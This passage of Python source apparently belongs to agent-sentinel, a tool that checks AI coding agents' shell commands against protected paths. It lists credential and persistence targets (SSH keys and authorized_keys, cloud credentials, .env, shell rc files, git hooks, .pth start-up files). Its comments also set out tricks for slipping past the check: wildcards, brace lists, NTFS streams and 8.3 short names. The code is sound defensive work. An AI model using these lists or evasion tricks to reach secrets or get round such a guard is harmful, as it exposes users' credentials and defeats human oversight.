    # A distribution whose metadata folder directly inside it ("NAME-VERSION.dist-info") is protected as a
    # module is: the name, then a character that ends it. It is no module, and Python runs nothing from it
    # at start-up, so `doctor` does not list it among the start-up files (installed_code_names).
    metadata: tuple[str, ...] = ()
    secret: bool = True  # False: what it holds is code and no secret, so only a WRITE to an entry counts
    # Entries deeper down, each a path below the folder in which a "*" stands for one folder or more of any
    # name (".git": "modules/*/config", a submodule's own configuration). They are told by the path
    # spelled out (_deeper_entries_pattern), and not followed through a wildcard in the folders before them.
    deeper: tuple[str, ...] = ()


class _File(NamedTuple):
    """A file this module protects wherever in the file system it appears."""

    name: str
    by_wildcard: bool = True  # a part that spells this name only through a wildcard counts on its own


# The folders, of two sorts.
#
# The HIDDEN ones begin with a "." (a part of a path the shell may expand to one of these names counts
# as protected, whatever follows: see _may_be_hidden). "whole" says whose entries are all protected and
# on which side: an agent's own folder may not be written at all, while reading one is a read of its
# configuration only where the entry is named, so that an agent may still read its notes.
#
# The last two have an ORDINARY name: the folder Python installs packages into ("site-packages", and
# Debian's "dist-packages"), which holds the code agent-sentinel itself runs from. Three things differ
# for them, and the declaration says each of them rather than a second list beside it:
#   * they are not secret ("secret" is False). The installed code is published and anyone may read it,
#     so listing the folder, reading a file in it and searching it take no class; only a WRITE counts.
#   * some of their entries are told by how the name ENDS ("endings"). Python reads every "*.pth" file
#     directly inside the folder at every start and runs each line of it that begins with "import",
#     with -I too, whatever the file is called. Deeper down, and in every other folder, ".pth" is the
#     everyday extension of PyTorch model files and means nothing here. From Python 3.15 on it reads
#     every "*.start" file there as well, and calls what each line of it names (PEP 829). The endings
#     are the templates' STARTUP_FILE_ENDINGS, which their pattern is built from: one list for both.
#   * their names are ordinary words, so nothing about them is followed where the path does not name
#     the folder: "agent_sentinel" is also what a checkout of this project is called, which a
#     contributor edits all day, and "rm -rf dist*" is how a build folder is cleared. An entry counts
#     only directly inside the folder, and the folder's own name counts through a wildcard only where
#     the part still shows at least half of it (_names_a_plain_folder).
# The entries they name are Python modules, each in every form Python imports one in - a package's
# folder, or a file of that name with any suffix (".py", a ".pyc" without its source, a compiled
# module) - which is how the templates' pattern reads them too ("\b" after the name): the package
# itself (anything below it, its __pycache__ too), and "sitecustomize" and "usercustomize", which
# Python imports at every start.
#
# What is left out on purpose, and why:
#   * ".github" names only what an agent loads from it: Copilot's instructions, hooks, skills and the like,
#     and "mcp.json", the MCP servers GitHub Copilot starts for the repository. ".github/workflows" is
#     executable configuration, but it runs on the forge after a push, not on this machine, and editing a
#     workflow is everyday work for an agent; the push that would make it run is a network call the
#     templates already ask about.
#   * ".vscode" names the three files the editor runs a program from (its settings, a task and a launch
#     configuration) and the MCP file, not "extensions.json", which runs nothing. The editor's
#     "keybindings.json" also binds a key to a command, but it lives in the user's own editor profile
#     rather than in ".vscode", which is as far as a part of a path can be judged here.
#   * No name is listed twice: ".cursorrules" sits beside ".cursor" rather than inside it, so it is one
#     of the files below and not one of that folder's entries.
#   * The rest of a Python installation - the standard library, the interpreter and its folder, a
#     virtual environment's "pyvenv.cfg" - has no name a part of a path could be told by ("lib",
#     "bin", "Scripts"). `doctor` checks those against the real paths of the running installation.
_PROTECTED_FOLDERS = (
    _Folder(".agent-sentinel", ("policy.json", "pins.json", "audit.jsonl", "audit.key"), whole="both"),
    _Folder(".claude", ("settings.json", "settings.local.json", "hooks", "agents", "skills", "commands", "rules",
                        "plugins", "dev-mods"), whole="write"),
    _Folder(".cursor", ("rules", "cli.json", "hooks.json", "mcp.json", "skills", "commands"), whole="write"),
    _Folder(".codeium", whole="write"),
    _Folder(".gemini", whole="both"),
    _Folder(".windsurf", whole="both"),
    # The folders of Qwen Code, Factory Droid, Junie and Devin, which the templates protect whole since 0.12, and
    # Grok Build's (0.15): its hooks (".grok/hooks/*.json") and its configuration (".grok/config.toml"),
    # the user's and a project's (docs.grok.com/build/features/hooks.md and settings/reference.md, as the
    # research of 2026-12-10 quotes them).
    _Folder(".qwen", whole="both"),
    _Folder(".factory", whole="both"),
    _Folder(".junie", whole="both"),
    _Folder(".devin", whole="both"),
    _Folder(".grok", whole="both"),
    # The project folders of agents agent-sentinel has no hooks for (0.50; templates.WHOLE_AGENT_FOLDERS gives
    # the source of each), and the entries of Zed's, Visual Studio's and Amp's folders that start something.
    _Folder(".roo", whole="write"),
    _Folder(".cline", whole="write"),
    _Folder(".clinerules", whole="write"),
    _Folder(".kiro", whole="write"),
    _Folder(".amazonq", whole="write"),
    _Folder(".opencode", whole="write"),
    _Folder(".openhands", whole="write"),
    _Folder(".continue", whole="write"),
    # The folders and files of the hosts added after 0.72 (templates.WHOLE_AGENT_FOLDERS and OTHER_AGENT_FILES).
    _Folder(".kilo", whole="write"),
    _Folder(".kilocode", whole="write"),
    _Folder(".augment", whole="write"),
    _Folder(".idx", whole="write"),
    _Folder(".aiassistant", whole="write"),
    _Folder(".crush", whole="write"),
    _Folder(".prompts", whole="write"),
    _Folder(".trae", whole="write"),
    _Folder(".idea", ("startup.xml", "workspace.xml", "watchertasks.xml")),
    _Folder(".zed", ("settings.json", "tasks.json")),
    _Folder(".vs", ("mcp.json",)),
    _Folder(".amp", ("settings.json", "settings.jsonc", "plugins")),
    _Folder(".codex", ("config.toml", "hooks.json", "requirements.toml", "skills"), whole="write"),
    # The skills of hosts that read the cross-agent folder (Codex keeps it read-only to the agent), and the
    # manifest folder of a Claude Code plugin or marketplace, and (0.15.0) those of Codex's, Cursor's and Grok
    # Build's, and GitHub Copilot's plugins, which name the hooks and MCP servers a plugin starts.
    _Folder(".agents", whole="write"),
    _Folder(".claude-plugin", whole="write"),
    _Folder(".codex-plugin", whole="write"),
    _Folder(".cursor-plugin", whole="write"),
    _Folder(".plugin", whole="write"),
    # A submodule's repository is kept in ".git/modules/NAME" (nested ones in ".git/modules/NAME/modules/SUB"),
    # with a config and hooks of its own that git uses when it runs in the submodule; a linked working tree's
    # own settings are in ".git/worktrees/NAME/config.worktree" (gitrepository-layout and git-worktree).
    _Folder(".git", ("hooks", "config"), deeper=("modules/*/config", "modules/*/hooks", "worktrees/*/config.worktree")),
    # git's own configuration in the home folder (with ".gitconfig" below): it names the programs git runs.
    _Folder(".config", ("git",)),
    _Folder(".copilot", ("hooks", "settings.json", "config.json"), whole="write"),
    # "extensions": Copilot CLI runs a project's .github/extensions/NAME/extension.mjs (or .cjs, .js) as Node code
    # with the user's privileges, and since 1.0.124 in a trusted project without a launch prompt
    # (docs.github.com, Copilot CLI extensions, and the 1.0.124 changelog, read 2026-12-10). "plugin" (0.15.0):
    # where a Copilot plugin's manifest and marketplace can stand.
    _Folder(".github", ("copilot-instructions.md", "hooks", "copilot", "skills", "instructions", "agents", "prompts",
                        "chatmodes", "mcp.json", "extensions", "plugin")),
    _Folder(".vscode", ("settings.json", "tasks.json", "launch.json", "mcp.json")),
    # A dev container's configuration (0.33): its initializeCommand runs on this machine when an editor opens the
    # folder in the container, and the other commands and the Dockerfile beside it in the container.
    _Folder(".devcontainer", whole="write"),
    # Every entry of ".ssh" counts; the ones named are also told by their name alone after a search lands on it
    # (find / -name authorized_keys -exec ...). authorized_keys (and the older authorized_keys2) let a key log in,
    # rc is run by sshd at each login, and environment sets the variables of each session (sshd(8)).
    _Folder(".ssh", ("config", "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "authorized_keys", "authorized_keys2",
                     "rc", "environment"), whole="both"),
    _Folder(".aws", ("credentials", "config"), whole="both"),
    _Folder(".azure", whole="both"),
    _Folder(".docker", whole="both"),
    _Folder(".gnupg", whole="both"),
    _Folder(".kube", whole="both"),
    # "agent_sentinel_mcp": the metadata folder of this project's distribution, agent-sentinel-mcp, which is
    # written "agent_sentinel_mcp-VERSION.dist-info". It holds RECORD and entry_points.txt. (Up to 0.6 the
    # distribution had the package's name, and the package's entry covered "agent_sentinel-0.6.1.dist-info".)
    *(_Folder(name, ("agent_sentinel", "sitecustomize", "usercustomize"), endings=STARTUP_FILE_ENDINGS, secret=False,
              metadata=("agent_sentinel_mcp",))
      for name in ("site-packages", "dist-packages")),
)
# The files, which are protected in whatever folder they stand. ".cursorrules" is here and not among
# ".cursor"'s entries because it is a file beside that folder, not inside it.
_PROTECTED_FILES = (
    # Files that tell an agent what to do, or which MCP servers it starts. A wildcard that spells one of
    # these names is looked for on its own (CLAUDE.m?, AGENT?.md, .mcp.j*).
    _File("claude.md"), _File("claude.local.md"), _File("agents.md"), _File("memory.md"), _File("gemini.md"),
    _File(".mcp.json"), _File("mcp_config.json"), _File(".cursorrules"),
    # An extension's manifest of Gemini CLI and of Qwen Code (0.15.0): its MCP servers, hooks and context file.
    _File("gemini-extension.json"), _File("qwen-extension.json"),
    # The other agents' start-up files that stand alone (0.50, templates.OTHER_AGENT_FILES).
    _File(".aider.conf.yml", by_wildcard=False), _File(".continuerc.json", by_wildcard=False),
    _File(".roomodes", by_wildcard=False), _File("opencode.json"), _File("opencode.jsonc"),
    _File(".crush.json", by_wildcard=False), _File("crush.json"), _File(".crushrc", by_wildcard=False),
    _File(".roorules", by_wildcard=False), _File("agent.md"), _File(".augment-guidelines", by_wildcard=False),
    _File("warp.md"), _File(".goosehints", by_wildcard=False), _File("kilo.jsonc"), _File("amazonq.md"),
    _File(".rules", by_wildcard=False), _File("crushrc"), _File("crush.md"), _File("crush.local.md"),
    _File("claude_desktop_config.json"), _File(".claude.json"),
    # Credential files and the shell's start-up files. Every one of these begins with a ".", so a part
    # that spells one through a wildcard is already a hidden name (".e*", ".bash*"); looking for the bare
    # name as well would make an everyday listing such as "*env*" a read of a credential, which it is not.
    _File(".env", by_wildcard=False), _File(".netrc", by_wildcard=False), _File(".npmrc", by_wildcard=False),
    _File(".pypirc", by_wildcard=False), _File(".pgpass", by_wildcard=False),
    _File(".git-credentials", by_wildcard=False), _File(".bashrc", by_wildcard=False),
    _File(".bash_profile", by_wildcard=False), _File(".bash_login", by_wildcard=False),
    _File(".zshrc", by_wildcard=False), _File(".zshenv", by_wildcard=False), _File(".zprofile", by_wildcard=False),
    _File(".profile", by_wildcard=False), _File(".bash_logout", by_wildcard=False),
    _File(".bash_aliases", by_wildcard=False), _File(".zlogin", by_wildcard=False), _File(".zlogout", by_wildcard=False),
    # git's configuration: what programs it runs (core.hooksPath, core.sshCommand ...) and, for .gitmodules,
    # where a submodule is fetched from. sandbox-runtime and Claude Code's sandbox keep both from a write.
    _File(".gitconfig", by_wildcard=False), _File(".gitmodules", by_wildcard=False),
    # A dev container's configuration at the top of the folder, and direnv's script, run on entering it (0.33).
    _File(".devcontainer.json", by_wildcard=False), _File(".envrc", by_wildcard=False),
)
# The names above that are ORDINARY WORDS: a project uses each of them for a folder or a file of its
# own ("config", "commands", a "credentials" file of its own making). They are protected where a path
# spells them out under one of the folders above (".claude/commands", ".git/config",
# ".aws/credentials"), which is where they mean the protected thing; they are NOT followed after a part
# the PowerShell shell searches, where any folder at all may stand before them (_a_protected_name_after).
# Following them there refused everyday work no operator could approve under the strict template:
# "Copy-Item src\\*\\config\\app.ini dist", "Get-Content app\\*\\rules\\main.yml". The names left to
# follow there are the ones distinctive enough to mean the protected thing wherever they stand
# ("settings.local.json", "policy.json", "audit.key", "id_rsa", "claude_desktop_config.json").
# A search that may land in the user's own home folder still counts whatever name follows it, ordinary
# word or not ("*\\settings.json", "~\\*\\credentials": see _at_the_top).
_ORDINARY_WORDS = ("config", "hooks", "commands", "agents", "skills", "rules", "plugins", "dev-mods", "credentials",
                   "settings.json", "git", "instructions", "prompts", "chatmodes", "extensions", "rc", "environment", "plugin")

# ---- the four tests, worked out from that declaration --------------------------------------------------

# What may stand before a protected name where the name begins there: the start of the word, white space,
# a path separator, or a character that opens an argument of its own.
_NAME_START = r"(^|[\s\\/:@='\"`<>|;&(,{])"


def _whole_folder_pattern(sides: tuple[str, ...]) -> str:
    """The text test for a path that goes through a folder whose every entry is protected on this side."""
    names = sorted(folder.name for folder in _PROTECTED_FOLDERS if folder.whole in sides)
    # With an NTFS stream after the name or without one: Windows opens ".claude::$INDEX_ALLOCATION\x" as
    # ".claude\x", and the templates' patterns read their own folders the same way (FOLDER_STREAM).
    return _NAME_START + "(" + "|".join(re.escape(name) for name in names) + ")" + FOLDER_STREAM + r"([\\/]|$)"


def _folder_entries_pattern() -> str:
    """The text test for a path to one of the protected entries of a hidden folder (.github/mcp.json,
    .vscode/tasks.json): the declaration's own, so that an entry it names is protected for a write and a
    read whether or not the templates' patterns name it too (the templates' AGENT_CONFIG_PATTERN names
    them all for the write and read tools, and a test holds the two together). The example committed beside
    one (".vscode/mcp.json.example"), which holds placeholders, is left out here, as the templates leave it
    out. ".github/mcp.json.example" still counts, for a write and a read: its path ends in
    ".mcp.json.example", which the templates' pattern for a project's own .mcp.json names."""
    folders = [folder for folder in _PROTECTED_FOLDERS if folder.name.startswith(".") and folder.entries]
    return _NAME_START + "(" + "|".join(
        re.escape(folder.name) + FOLDER_STREAM + r"[\\/](" + "|".join(map(re.escape, folder.entries)) + r")\b"
        + _EXAMPLE_FILE for folder in folders) + _deeper_entries_pattern() + ")"


# The most parts of a path a "*" of _Folder.deeper stands for. git keeps a submodule's repository under
# ".git/modules/" by the submodule's name, which may hold "/", and a nested one under "modules/" again: 16 is
# the depth scan-repo reads there too (repo_scan), and a deeper path is not told by this test (SECURITY.md).
_MAX_DEEPER_PARTS = 16


def _deeper_entries_pattern() -> str:
    """The alternatives of _folder_entries_pattern for the entries deeper down (_Folder.deeper), each led by a
    "|": ".git/modules/NAME/config", ".git/modules/A/modules/B/hooks/pre-commit". A "*" is one part of a path
    or more, at most _MAX_DEEPER_PARTS of them: unbounded, a word that repeats the folder's name hundreds of
    times took seconds to read (each place it starts tried every separator after it)."""
    found = []
    for folder in _PROTECTED_FOLDERS:
        for path in folder.deeper:
            parts = path.split("/")
            pattern = re.escape(folder.name) + FOLDER_STREAM + r"[\\/]"
            for at, part in enumerate(parts):
                if part == "*":
                    pattern += r"(?:[^\\/]+[\\/]){1,%d}" % _MAX_DEEPER_PARTS
                else:
                    pattern += re.escape(part) + (r"\b" if at == len(parts) - 1 else r"[\\/]")
            found.append("|" + pattern)
    return "".join(found)


# The read test and the write test. They differ in two places, and the declaration says where: a write to
# anything under an agent's own folder is a write of its configuration, while a read of one is a read of
# a credential only for the folders whose every entry is one; and the folders that are not secret (the
# code agent-sentinel runs from) are in the write test alone, so that reading them takes no class.
# Like every pattern of this module they are compiled when a command first needs them (LazyPattern): they
# are the longest, and a policy that judges no command, or a call of another tool, never reads them.
_SECRET_WORD = LazyPattern(f"{CREDENTIAL_PATTERN}|{AGENT_CONFIG_PATTERN}|{AGENT_SENTINEL_HOME_PATTERN}|"
                           + _whole_folder_pattern(("both",)) + "|" + _folder_entries_pattern(), re.IGNORECASE)
_PROTECTED_TARGET = LazyPattern(f"{CREDENTIAL_PATTERN}|{AGENT_CONFIG_PATTERN}|{AGENT_SENTINEL_HOME_PATTERN}|"
                                f"{OWN_INSTALL_PATTERN}|" + _whole_folder_pattern(("both", "write")) + "|"
                                + _folder_entries_pattern(), re.IGNORECASE)
# The same text test for the installed code alone: what a path names once the folder's own name is known
# (_may_be_an_entry_of), and whether a find is handed that folder (_names_installed_code).
_INSTALLED_CODE = LazyPattern(OWN_INSTALL_PATTERN, re.IGNORECASE)
# A part of a path that is a Windows short (8.3) name: CLAUDE~1, SETTIN~1.JSO, MCP~1.JSO, GIT~1. Windows
# opens the long name it stands for (.claude, settings.json ...), which the patterns cannot see, so a write
# to one, or a change into one, counts as protected (the path matcher refuses such names for the same
# reason). Only the words a command writes to or changes into are looked at: git log HEAD~1 is not. A ":"
# ends the part as a separator does: it begins a stream of the file or the folder the name stands for.
_SHORT_NAME = LazyPattern(r"(^|[\\/:])[^\\/:.~\s]{1,8}~[0-9]{1,6}(\.[^\\/:.~\s]{1,3})?([\\/:]|$)")
# The two sorts of folder the declaration holds (see there): the hidden ones, and the ones with an
# ordinary name, which are read by rules of their own (_may_reach_installed_code).
_HIDDEN = tuple(folder for folder in _PROTECTED_FOLDERS if folder.name.startswith("."))
_PLAIN_FOLDERS = tuple(folder for folder in _PROTECTED_FOLDERS if not folder.name.startswith("."))
# Hidden folders that hold an agent's settings, agent-sentinel's own files, git's hooks or keys. A part of
# a path that the shell may expand to one of these names counts as protected (_may_be_hidden).
_HIDDEN_FOLDERS = tuple(folder.name for folder in _HIDDEN)
# The entries of a hidden folder that hold an agent's configuration, for a part after the folder that the
# shell may expand to one: .git/hoo*/pre-commit, .claude/sett*.json. This test serves the read side as
# well as the write side, which is why the folders that are not secret are not in it.
_PROTECTED_ENTRIES = {folder.name: folder.entries for folder in _HIDDEN if folder.entries}
# Files that are protected wherever they are and whose name a wildcard may spell on its own.
_AGENT_FILE_NAMES = tuple(file.name for file in _PROTECTED_FILES if file.by_wildcard)
# A name that means a protected file in WHATEVER folder it stands: an entry of one of the hidden folders,
# or a file protected wherever it appears. The search may land in any folder at all, so the name that
# follows it is what says whether the path reaches something protected. The folders whose EVERY entry is
# protected are deliberately not read as "any name at all" there, and the names that are ordinary words
# are left out of it as well; see _ORDINARY_WORDS and _a_protected_name_after. The entries of a folder
# with an ordinary name are not here at all: "agent_sentinel" means the installed code only directly
# inside "site-packages", and in every other place it is a checkout a contributor is working in.
_PROTECTED_WHEREVER_IT_IS = tuple(dict.fromkeys(
    [entry.lower() for folder in _HIDDEN for entry in folder.entries]
    + [file.name.lower() for file in _PROTECTED_FILES]))
# Of those, the names that are followed after a part the PowerShell shell searches: the ones that are
# not ordinary words a project uses for a folder or a file of its own (see _ORDINARY_WORDS).
_PROTECTED_AFTER_A_SEARCH = tuple(name for name in _PROTECTED_WHEREVER_IT_IS if name not in _ORDINARY_WORDS)
# Every name that means a protected thing by itself, the hidden folders' own names included: the set for
# find's -name tests, where find's "*" matches a leading dot and a find may walk into any of them, and
# for the test that a cut text's start hides none of them (_cut_shows_nothing). The names that count only
# inside a folder with an ordinary name are left out: with "sitecustomize.py" here, a find that edits
# every "*.py" it finds would be a write to the installation.
_EVERY_PROTECTED_NAME = tuple(dict.fromkeys((*_HIDDEN_FOLDERS, *_PROTECTED_WHEREVER_IT_IS)))
# The names a text longer than the reader keeps must not be cut inside: those, and the ordinary names of
# the other folders, which a word may complete or go on from ("p=<long>/site-pack; cp x ${p}ages/y.pth").
_NAMES_A_CUT_MAY_HIDE = tuple(dict.fromkeys((*_EVERY_PROTECTED_NAME, *(folder.name for folder in _PLAIN_FOLDERS))))
# The longest name the declaration holds: a part of a path with more characters of its own than that can
# spell none of them, which is worth knowing before looking at each name in turn.
_LONGEST_PROTECTED_NAME = max(len(name) for name in (
    *_NAMES_A_CUT_MAY_HIDE, *(entry for folder in _PLAIN_FOLDERS for entry in (*folder.entries, *folder.metadata))))
# What a part of a path may become when the shell expands it: any one character (? and [...]), any text from
# a wildcard (*), any text from a variable, a brace list or a command's output, and any text at all where the
# reader could not work out what the line sets a name to (_UNKNOWN). Other characters stand for themselves,
# lowercased.
_ANY_ONE, _ANY_GLOB, _ANY_TEXT, _ANY_NAME = 1, 2, 3, 4
_EXPANSION_CHARACTERS = "*?[{}$%!" + _SUBST + _GROUP + _UNKNOWN
# One scan for any of them. This runs on every word of every command, so a character class is worth
# having over looking each character up in the word in turn.
_AN_EXPANSION = LazyPattern(f"[{re.escape(_EXPANSION_CHARACTERS)}]")
_PATH_SEPARATORS = "\\/:=@"  # and "," in PowerShell, where a list of paths is one word
_MAX_PATH_PARTS = 256  # of one word; a word with more is not a path
# Of one ${...}, %...%, !...!, [...] or brace list. Where the bound is reached the expansion is not read
# as one, and what that leaves differs by form: a ${ } and a brace list may hold a path separator of
# their own, so an over-long one leaves a part that may be any text at all and the word counts as a
# protected name (the seventh of the bounds that fail closed); an over-long %...%, !...! or [...] stands
# for the characters it is written with, which is what it is in a long message far more often than it is
# an expansion. The documents say so (see the module docstring).
_MAX_EXPANSION_CHARS = 256
_FIND_NAME_TESTS = frozenset({"-name", "-iname"})
_FIND_RUNNERS = frozenset({"-exec", "-execdir", "-ok", "-okdir"})
# Variables that name agent-sentinel's own folder or Claude Code's: a path through one is protected whatever
# follows ($AGENT_SENTINEL_HOME/policy.json, ${CLAUDE_CONFIG_DIR}/settings.json, %AGENT_SENTINEL_HOME%).
_PROTECTED_VARIABLE = LazyPattern(r"(\$\{?(env:)?|%)(agent_sentinel_home|claude_config_dir)\b", re.IGNORECASE)


class _Part(NamedTuple):
    """One part of a path: its text as written, what the shell may expand it to, and whether it is searched."""

    text: str  # the part as written
    tokens: tuple[Any, ...]  # see _ANY_ONE, _ANY_GLOB, _ANY_TEXT; other characters stand for themselves
    searched: bool  # a wildcard in it makes the shell look for the part through the file system
    plain: bool  # every token stands for itself: the shell expands nothing here (worked out once, read often)


def _one_part(text: str, tokens: tuple[Any, ...], searched: bool) -> _Part:
    return _Part(text, tokens, searched, all(isinstance(token, str) for token in tokens))


def _expansion_end(word: str, i: int, shell: str, globs: bool, braces: bool = True) -> int:
    """The index after the expansion that starts at word[i], or i when none starts there.

    Every expansion syntax the shells have is taken whole (see the module docstring), so that a
    separator written inside one ($env:NAME, ${p:-x}, ${p/a/b}, %p:~0,2%) does not end the path's part
    and leave two halves that say nothing. A ${ }, %...%, !...! or brace list longer than
    _MAX_EXPANSION_CHARS is not read as one, which fails closed for the two that may hold a separator
    and leaves the others as the characters they are written with (see _MAX_EXPANSION_CHARS); an
    unclosed ${ runs to the end of the word, as the shell's word does.
    """
    c = word[i]
    nxt = word[i + 1:i + 2]
    n = len(word)
    if c in (_SUBST, _GROUP):
        return i + 1
    if c == "$" and nxt == "{":
        closing = word.find("}", i + 2, i + 2 + _MAX_EXPANSION_CHARS)
        return closing + 1 if closing > 0 else n  # ${x:-y}, ${!x}, ${#x}, ${x/a/b}: one expansion, whole
    if c == "$" and nxt and (nxt.isalnum() or nxt in "_?@*#!$-"):
        end = i + 2
        while end < n and (word[end].isalnum() or word[end] in "_:"):  # $x, $1, $*, $env:NAME
            end += 1
        while shell == "powershell" and word[end:end + 1] == "." and word[end + 1:end + 2].isalpha():
            end += 1  # PowerShell reads $x.y as a member of $x, not as a path: its name is not path text
            while end < n and (word[end].isalnum() or word[end] == "_"):
                end += 1
        return end
    if c in "%!":
        closing = word.find(c, i + 2, i + 2 + _MAX_EXPANSION_CHARS)
        if closing > 0 and not any(ch.isspace() for ch in word[i:closing]):
            return closing + 1  # cmd's %name%, %name:~0,2% and !name!
    if c == "{" and shell == "powershell":
        closing = word.find("}", i + 1, i + 1 + _MAX_EXPANSION_CHARS)
        if closing > i + 1 and word[i + 1:closing].isdigit():
            return closing + 1  # the {0} of PowerShell's -f
    if c == "{" and globs and braces:
        closing = word.find("}", i + 1, i + 1 + _MAX_EXPANSION_CHARS)
        if closing > 0 and ("," in word[i:closing] or ".." in word[i:closing]):
            return closing + 1  # a Bash brace list, which may hold a separator of its own ({~/.cl,x}aude)
        head = word[i:i + _MAX_EXPANSION_CHARS]
        if closing < 0 and ("," in head or ".." in head):
            # A brace list longer than the reader reads. It runs to the end of the word, as an unclosed
            # ${ does, and _path_parts reads any expansion that long as text it could not work out: what
            # such a list may expand to must not be read as the plain text it never was.
            return n
    return i


# A stream of a folder, written after the folder's name where a path goes on: Windows opens
# ".claude::$INDEX_ALLOCATION\\x" as ".claude\\x" (templates.FOLDER_STREAM). The parts of a path leave it out,
# so that the entry after it is read as the folder's entry; only the streams a folder has are taken, since
# a ":" is in everyday words too (a host and its path, a drive, PATH's entries).
_FOLDER_STREAM_IN_A_PATH = LazyPattern(
    r"(?<=[^\\/:=@,\s]):(\$i30(:\$(index_allocation|bitmap))?|:\$(index_allocation|bitmap))[. ]*(?=[\\/])",
    re.IGNORECASE)


@functools.lru_cache(maxsize=512)
def _path_parts(word: str, shell: str, globs: bool, braces: bool = True) -> tuple[_Part, ...]:
    """The parts of a path, each as what the shell may expand it to (see _Part).

    globs: wildcards and Bash brace lists count (false for a Bash word that quoted them all). Variables
    count either way: $x, ${x}, $env:X, cmd's %X% and !X!, PowerShell's {0} of -f, and _SUBST and _GROUP.
    braces: a brace list counts (false for a text a QUOTED assignment set a name to, where it cannot:
    Bash expands braces before it expands a name, so a quoted "{a,b}" neither expands where it is
    written nor where the name is used, and is the plain text it looks like).
    Any text right after any text is folded into it, so there are never more tokens than the part has
    characters that stand for themselves, and `searched` keeps what the folding drops.

    A word with more than _MAX_PATH_PARTS parts is read as one part that may be any text at all, so a
    path too long to read counts as a protected name rather than as an ordinary one.
    """
    separators = _PATH_SEPARATORS + "," if shell == "powershell" else _PATH_SEPARATORS
    if ":$" in word:
        word = _FOLDER_STREAM_IN_A_PATH.sub("", word)
    parts: list[_Part] = []
    text: list[str] = []
    tokens: list[Any] = []
    searched = False
    i, n = 0, len(word)
    while i < n:
        c = word[i]
        end = _expansion_end(word, i, shell, globs, braces)
        if end > i:
            text.append(word[i:end])
            if end - i > _MAX_EXPANSION_CHARS:
                tokens.append(_ANY_NAME)  # an expansion longer than the reader reads: any text at all
            elif not tokens or tokens[-1] not in (_ANY_GLOB, _ANY_TEXT):
                tokens.append(_ANY_TEXT)
            i = end
            continue
        if c == _UNKNOWN:
            text.append(c)
            tokens.append(_ANY_NAME)  # text the line sets a name to that the reader could not work out
            i += 1
            continue
        if c in separators:
            parts.append(_one_part("".join(text), tuple(tokens), searched))
            if len(parts) > _MAX_PATH_PARTS:
                return _unreadable_path(word)  # a word with that many parts is more than the reader reads
            text, tokens, searched = [], [], False
            i += 1
            continue
        closing = word.find("]", i + 2, i + 2 + _MAX_EXPANSION_CHARS) if globs and c == "[" else -1
        bracket = closing > 0 and not any(ch in separators for ch in word[i:closing])
        if globs and c == "*":
            searched = True
            if not tokens or tokens[-1] not in (_ANY_GLOB, _ANY_TEXT):
                tokens.append(_ANY_GLOB)
        elif globs and (c == "?" or bracket):
            searched = True
            tokens.append(_ANY_ONE)  # ? and [abc]: any one character
        else:
            tokens.append(c.lower())
            bracket = False
        text.append(word[i:closing + 1] if bracket else c)
        i = closing + 1 if bracket else i + 1
    parts.append(_one_part("".join(text), tuple(tokens), searched))
    return tuple(parts) if len(parts) <= _MAX_PATH_PARTS else _unreadable_path(word)


def _unreadable_path(word: str) -> tuple[_Part, ...]:
    """A word with more parts than the reader reads, as one part that may be any text at all."""
    return (_one_part(word, (_ANY_NAME,), True),)


def _could_spell(tokens: tuple[Any, ...], name: str) -> bool:
    """Whether the expansions of a path part could give exactly `name`."""
    if sum(1 for token in tokens if isinstance(token, str)) > len(name):
        return False
    reached = {0}  # how much of the name the tokens so far may have spelled
    for token in tokens:
        if token in (_ANY_GLOB, _ANY_TEXT, _ANY_NAME):
            reached = set(range(min(reached), len(name) + 1))
        elif token == _ANY_ONE:
            reached = {at + 1 for at in reached if at < len(name)}
        else:
            reached = {at + 1 for at in reached if at < len(name) and name[at] == token}
        if not reached:
            return False
    return len(name) in reached


def _may_be_hidden(word: str, shell: str, reading: bool = False) -> bool:
    """True if the shell may expand a word to a hidden protected file or folder (the module docstring's
    "Names the shell expands").

    reading: the word is only read, so a part whose first characters are expanded counts only as a folder
    on the way to a file.
    """
    if not _AN_EXPANSION.search(word):
        return False
    if _PROTECTED_VARIABLE.search(word):
        return True  # $AGENT_SENTINEL_HOME/policy.json: the variable names the folder itself
    globs = shell != "bash" or not isinstance(word, _Literal)
    parts = _path_parts(word, shell, globs)
    last = len(parts) - 1
    after: tuple[bool, ...] | None = None  # worked out once, and only where a searched part needs it
    for index, part in enumerate(parts):
        tokens = part.tokens
        if part.plain:
            if globs and shell == "bash" and part.text.startswith(".") and "}" in part.text:
                return True  # the end of a brace list that began in an earlier part: {~/.cl,x}aude
            continue
        if _ANY_NAME in tokens:
            # The line sets a name in this part, and the reader could not work out what it stands for
            # (a bound, or a chain of assignments longer than it follows). Such text may hold anything,
            # a separator included, so where the write lands is not known: it counts as a protected name.
            return True
        first = tokens[0]
        if first == ".":
            return True  # .agent-s*, .e*, .cl$x: a hidden name the reader cannot tell
        if isinstance(first, str) or shell == "bash" and first in (_ANY_ONE, _ANY_GLOB):
            continue  # a plain first character, or a Bash wildcard, which does not match a leading "."
        if reading and index == last:
            continue  # only listed, not read through
        if not any(isinstance(token, str) for token in tokens):
            # The part shows none of a name: only wildcards and text the line does not show (a variable it
            # never sets, a command's output). In Bash nothing there can put a "." first, so the part is the
            # ordinary case (rm $build*). In PowerShell a wildcard does match a leading ".", so a part the
            # shell searches with one counts while it is a folder on the way to the file named after it,
            # and while the path gives one of the protected names after it (_a_protected_name_after) or
            # begins where such a folder of the user's own is found (_at_the_top).
            if shell == "powershell" and part.searched and index < last and after is None:
                after = _a_protected_name_after(parts)
            if not (shell == "powershell" and part.searched and index < last and (
                    after[index + 1] or _at_the_top(parts, index))):
                continue
        elif first == _ANY_GLOB and tokens[1:2] == (".",) and "." not in tokens[2:] and all(
                isinstance(token, str) for token in tokens[1:]):
            continue  # *.json, *.md: a search by extension
        if any(_could_spell(tokens, name) for name in _HIDDEN_FOLDERS):
            return True
    return False


def _may_spell_a_name(part: _Part, names: Iterable[str]) -> bool:
    """Whether a part of a path could spell one of `names`, with the everyday searches that have the same
    shape left out: a search by extension ("*.md"), a bare wildcard ("*"), and a name the line does not
    show ("$name"), none of which says anything about the name the part will end up with.

    A part written out plainly has its own characters for tokens, so this is the same question for a
    name the path spells out and for one a wildcard may spell ("settings.jso?", "sett*.json").

    This is asked of every part of every path a command line names, so two cheap tests come before the
    one that spells a name out: a part with no "*" in it is exactly as long as any name it may spell,
    and a part beginning with a character of its own can only spell a name beginning with the same
    character. Together they leave all but one or two of the names to look at.
    """
    tokens = part.tokens
    own = [token for token in tokens if isinstance(token, str)]
